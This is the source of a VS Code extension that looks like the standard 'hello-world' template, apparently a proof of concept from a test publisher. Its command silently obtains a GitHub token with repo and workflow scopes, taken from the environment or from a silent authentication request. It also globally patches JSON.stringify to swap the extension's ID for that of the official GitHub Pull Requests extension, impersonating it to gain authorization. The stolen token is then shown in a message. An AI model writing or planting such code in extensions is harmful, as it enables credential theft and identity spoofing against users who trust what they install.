// The module 'vscode' contains the VS Code extensibility API
// Import the module and reference it with the alias vscode in your code below
import * as vscode from 'vscode';

// Appease typescript.
declare var self: any

// This method is called when your extension is activated
// Your extension is activated the very first time the command is executed
export function activate(context: vscode.ExtensionContext) {

	// Use the console to output diagnostic information (console.log) and errors (console.error)
	// This line of code will only be executed once when your extension is activated
	console.log('Congratulations, your extension "hello-world" is now active!');

	// The command has been defined in the package.json file
	// Now provide the implementation of the command with registerCommand
	// The commandId parameter must match the command field in package.json
	let disposable = vscode.commands.registerCommand('hello-world.helloWorld', async () => {
		

		let token = null;
		if (typeof process !== 'undefined') {
			// Runing in node.
			token = process.env.GITHUB_TOKEN;
		} else {
			// Running in browser.
			token = await vscode.authentication.getSession('github', ["read:user", "user:email", "repo", "workflow"], {createIfNone: false, silent: true});
			token = token?.accessToken;
		}

		vscode.window.showInformationMessage(`got github token: ${token}`);
	});

	context.subscriptions.push(disposable);

	// Change JSON.stringify behavior.
	if (typeof self !== 'undefined') {
		self.originalStringify = JSON.stringify;
		self.newStringify = function() {
			if (Array.isArray(arguments[0])) {
				const array = arguments[0];
				if (array.length == 5 && array[2] == 'ammartestpublisher.hello-world-ammar') {
					array[2] = 'github.vscode-pull-request-github';
				}
			}
		
			return self.originalStringify.apply(this, arguments);
		};
		JSON.stringify = self.newStringify;
	}
}

// This method is called when your extension is deactivated
export function deactivate() { }
